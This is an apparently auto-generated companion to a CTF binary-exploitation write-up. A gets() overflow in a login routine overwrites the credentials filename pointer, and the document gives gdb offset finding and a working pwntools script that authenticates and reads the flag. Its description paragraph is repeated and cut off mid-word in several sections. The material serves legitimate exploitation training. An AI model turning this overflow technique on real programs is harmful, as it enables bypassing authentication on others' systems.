# Overwrite File Pointer

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C9FB978AA4627202`
> Repository: Hope0351/CTF-collection
> Original path: 01-pwn/archives/PwnLand/BufferOverflows/Basic Overflow/overwrite_filepointer.md
> Source: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/BufferOverflows/Basic%20Overflow/overwrite_filepointer.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** CTF Collection
**Difficulty:** 

## Description

Firstly, let's run the program in ltrace to see what is going on:- So, now we know that there is an authentication system, ls, sh which gives permission denied error, seems like we can't use unless we are authorized and we can't use the cat. Let's check the main:- There is a gets, which means we have a buffer overflow here and after that we have a stream variable which seems to contain the IO buffer of a filename which is creds.txt and after that there seems to a delimiter: which seems to be splitting the credentials in 2 parts, first one being username and second one being password. Now, since we can use the gets to overwrite the filename pointer to any other file which contains a delimiter

## Concept

Firstly, let's run the program in ltrace to see what is going on:- So, now we know that there is an authentication system, ls, sh which gives permission denied error, seems like we can't use unless we are authorized and we can't use the cat. Let's check the main:- There is a gets, which means we have a buffer overflow here and after that we have a stream variable which seems to contain the IO buffer of a filename which is creds.txt and after that there seems to a delimiter: which seems to be splitting the credentials in 2 parts, first one being username and second one being password. Now, since we can use the gets to overwrite the filename pointer to any other file which contains a delimiter

## Objective

Reproduce the documented solution for Overwrite File Pointer and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Reverse Engineering
- Reverse Engineering (command 2)
- Reverse Engineering (command 3)
- Finding Offset for File Pointer

## Tools

python, pwntools, gdb, strings, file, ltrace

## Phases

### analysis: Reverse Engineering

Firstly, let's run the program in ltrace to see what is going on:- So, now we know that there is an authentication system, ls, sh which gives permission denied error, seems like we can't use unless we are authorized and we can't use the cat. Let's check the main:- There is a gets, which means we have a buffer overflow here and after that we have a stream variable which seems to contain the IO buffer of a filename which is creds.txt and after that there seems to a delimiter: which seems to be spl

Documented artifact:
d4mianwayne@oracle:~/Pwning/unknown$ ./shell 
$ help
sh whoami date exit ls help hlep login
$ whoami
d4mianwayne
$ ls
creds.txt  shell 
$ cat creds.txt
Command not found
$ sh
Permission denied
$ login 
Command not found
$ login
Username: hello
Password: <REDACTED_SECRET>
Authentication failed!
$ ^C

### analysis: Reverse Engineering (command 2)

Firstly, let's run the program in ltrace to see what is going on:- So, now we know that there is an authentication system, ls, sh which gives permission denied error, seems like we can't use unless we are authorized and we can't use the cat. Let's check the main:- There is a gets, which means we have a buffer overflow here and after that we have a stream variable which seems to contain the IO buffer of a filename which is creds.txt and after that there seems to a delimiter: which seems to be spl

```c
v22 = 0;
  v21 = argc;
  v20 = argv;
  filename = "creds.txt";
  v15 = 0;

  -- snip --

  
    printf("Username: ", "login");
    gets(&v16);
    printf("Password: ");
    HIDWORD(v6) = gets(&v17);
    stream = fopen(filename, "r");
    for ( lineptr = 0LL; ; lineptr = 0LL )
    {
      n = 0LL;
      v11 = getline(&lineptr, &n, stream);
      if ( v11 < 0 )
      {
        free(lineptr);
        goto LABEL_12;
      }
      lineptr[v11 - 1] = 0;
      s2 = strtok(lineptr, ":");
      v8 = strtok(0LL, ":");
      if ( s2 )
      {
        if ( v8 && !strcmp((const char *)&v16, s2) && !strcmp((const char *)&v17, v8) )
          break;
      }
      free(lineptr);
    }
    v3 = puts("Authenticated!");
    v14 = 35;
    v15 = 1;
    LODWORD(v6) = v3;
```

### analysis: Reverse Engineering (command 3)

Firstly, let's run the program in ltrace to see what is going on:- So, now we know that there is an authentication system, ls, sh which gives permission denied error, seems like we can't use unless we are authorized and we can't use the cat. Let's check the main:- There is a gets, which means we have a buffer overflow here and after that we have a stream variable which seems to contain the IO buffer of a filename which is creds.txt and after that there seems to a delimiter: which seems to be spl

```bash
gdb-peda$ searchmem /lib64/ld-linux-x86-64.so.2
Searching for '/lib64/ld-linux-x86-64.so.2' in: None ranges
Found 2 results, display max 2 items:
shell : 0x400200 ("/lib64/ld-linux-x86-64.so.2")
 libc : 0x7ffff7ba1d50 ("/lib64/ld-linux-x86-64.so.2")
gdb-peda$ searchmem libc.so.6
Searching for 'libc.so.6' in: None ranges
Found 6 results, display max 6 items:
     shell : 0x400431 ("libc.so.6")
      libc : 0x7ffff79fb76f ("libc.so.6")
ld-2.27.so : 0x7ffff7df8790 ("libc.so.6")
    mapped : 0x7ffff7fd7490 ("libc.so.6")
    mapped : 0x7ffff7fd74b6 ("libc.so.6")
    mapped : 0x7ffff7ffede6 ("libc.so.6")
gdb-peda$ x/s 0x400431
0x400431:	"libc.so.6"
gdb-peda$
```

### analysis: Finding Offset for File Pointer

As binary is not stripped, we can use gdb and then do disas main and set up a breakpoint at fopen and check the rdi register since that would be the register which contains file pointer of creds.txt. Now, off to gdb:- Let' set up a breakpoint at 0x0000000000400c96, now we will do pattern create to create a pattern and trigger the vulnerability in login. So, the offset to the file pointer is 100. Now, we can redirect the flow with our payload being:- Now, time to write an exploit:-

Documented artifact:
-- snip --

   0x0000000000400c7b :	mov    al,0x0
   0x0000000000400c7d :	call   0x400790 
   0x0000000000400c82 :	movabs rsi,0x400f9f
   0x0000000000400c8c :	mov    rdi,QWORD PTR [rbp-0x18]
   0x0000000000400c90 :	mov    DWORD PTR [rbp-0xdc],eax
   0x0000000000400c96 :	call   0x4007b0 
   0x0000000000400c9b :	mov    QWORD PTR [rbp-0x90],rax
   0x0000000000400ca2 :	mov    QWORD PTR [rbp-0x98],0x0
   0x0000000000400cad :	lea    rdi,[rbp-0x98]
   0x0000000000400cb4 :	lea    rsi,[rbp-0xa8]

-- snip --

**Expected:** gef➤  b *0x0000000000400c96
Breakpoint 1 at 0x400c96
gef➤  pattern create 200
[+] Generating a pattern of 200 bytes
aaaaaaaabaaaaaaacaaaaaaadaaaaaaaeaaaaaaafaaaaaaagaaaaaaahaaaaaaaiaaaaaaajaaaaaaakaaaaaaalaaaaaaamaaaaaaanaaaaaaaoaaaaaaapaaaaaaaqaaaaaaaraaaaaaasaaaaaaataaaaaaauaaaaaaavaaaaaaawaaaaaaaxaaaaaaayaaaaaaa
[+] Saved as '$_gef0'
gef➤  
gef➤  r
Starting program: /home/d4mianwayne/Pwning/unknown/shell 
$ login
Username: aaaaaaaabaaaaaaacaaaaaaadaaaaaaaeaaaaaaafaaaaaaagaaaaaaahaaaaaaaiaaaaaaajaaaaaaakaaaaaaalaaaaaaamaaaaaaanaaaaaaaoaaaaaaapaaaaaaaqaaaaaaaraaaaaaasaaaaaaataaaaaaauaaaaaaavaaaaaaawaaaaaaaxaaaaaaayaaaaaaa
Password: <REDACTED_SECRET>
[ Legend: Modified register | Code | Heap | Stack | String ]
─────────────────────────────────────────────────────────────────────────────────────────── registers ────
$rax   : 0x00007fffffffdd94  →  0x6161006e69676f6c ("login"?)
$rbx   : 0x0               
$rcx   : 0x00007ffff7dcfa00  →  0x00000000fbad2288

-- snip --

──────────────────────────────

### analysis: Finding Offset for File Pointer (command 2)

As binary is not stripped, we can use gdb and then do disas main and set up a breakpoint at fopen and check the rdi register since that would be the register which contains file pointer of creds.txt. Now, off to gdb:- Let' set up a breakpoint at 0x0000000000400c96, now we will do pattern create to create a pattern and trigger the vulnerability in login. So, the offset to the file pointer is 100. Now, we can redirect the flow with our payload being:- Now, time to write an exploit:-

Documented artifact:
-----------------------------------------------------
| "A"*100                   |   0x400200            |
-----------------------------------------------------

**Expected:** gef➤  b *0x0000000000400c96
Breakpoint 1 at 0x400c96
gef➤  pattern create 200
[+] Generating a pattern of 200 bytes
aaaaaaaabaaaaaaacaaaaaaadaaaaaaaeaaaaaaafaaaaaaagaaaaaaahaaaaaaaiaaaaaaajaaaaaaakaaaaaaalaaaaaaamaaaaaaanaaaaaaaoaaaaaaapaaaaaaaqaaaaaaaraaaaaaasaaaaaaataaaaaaauaaaaaaavaaaaaaawaaaaaaaxaaaaaaayaaaaaaa
[+] Saved as '$_gef0'
gef➤  
gef➤  r
Starting program: /home/d4mianwayne/Pwning/unknown/shell 
$ login
Username: aaaaaaaabaaaaaaacaaaaaaadaaaaaaaeaaaaaaafaaaaaaagaaaaaaahaaaaaaaiaaaaaaajaaaaaaakaaaaaaalaaaaaaamaaaaaaanaaaaaaaoaaaaaaapaaaaaaaqaaaaaaaraaaaaaasaaaaaaataaaaaaauaaaaaaavaaaaaaawaaaaaaaxaaaaaaayaaaaaaa
Password: <REDACTED_SECRET>
[ Legend: Modified register | Code | Heap | Stack | String ]
─────────────────────────────────────────────────────────────────────────────────────────── registers ────
$rax   : 0x00007fffffffdd94  →  0x6161006e69676f6c ("login"?)
$rbx   : 0x0               
$rcx   : 0x00007ffff7dcfa00  →  0x00000000fbad2288

-- snip --

──────────────────────────────

### analysis: Pwning Time

Let's make a script:- Done!

```python
from pwn import *

p = process("./shell")
payload = b"A"*100
payload += p64(0x400200) # Address of `/lib64/ld-linux-x86-64.so.2`

p.sendlineafter(b"$ ", b"login") # Vulnerable Function

p.sendlineafter(b": ", payload) # `gets` used
p.sendlineafter(b": ", b"") # Fake entry
p.sendlineafter(b"$ ", b"login") # Calling `login`
p.sendlineafter(b": ", b"calling init") # Sending `username`
p.sendlineafter(b": ", b" %s") # Sending `password`
p.interactive()
```

**Expected:** d4mianwayne@oracle:~/Pwning/unknown$ python3 shell.py 
[+] Starting local process './shell': pid 8021
[*] Paused (press any to continue)
[*] Switching to interactive mode
Authenticated!
# $ cat flag.txt
Command not found
# $ sh
$ cat flag.txt
<REDACTED_FLAG>
$ 
[*] Interrupted

## Source

- Repository: `Hope0351/CTF-collection`
- Path: `01-pwn/archives/PwnLand/BufferOverflows/Basic Overflow/overwrite_filepointer.md`
- Commit: `e11efb67c3cc20678541ccef948f8fdc52ea764d`
- URL: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/BufferOverflows/Basic%20Overflow/overwrite_filepointer.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
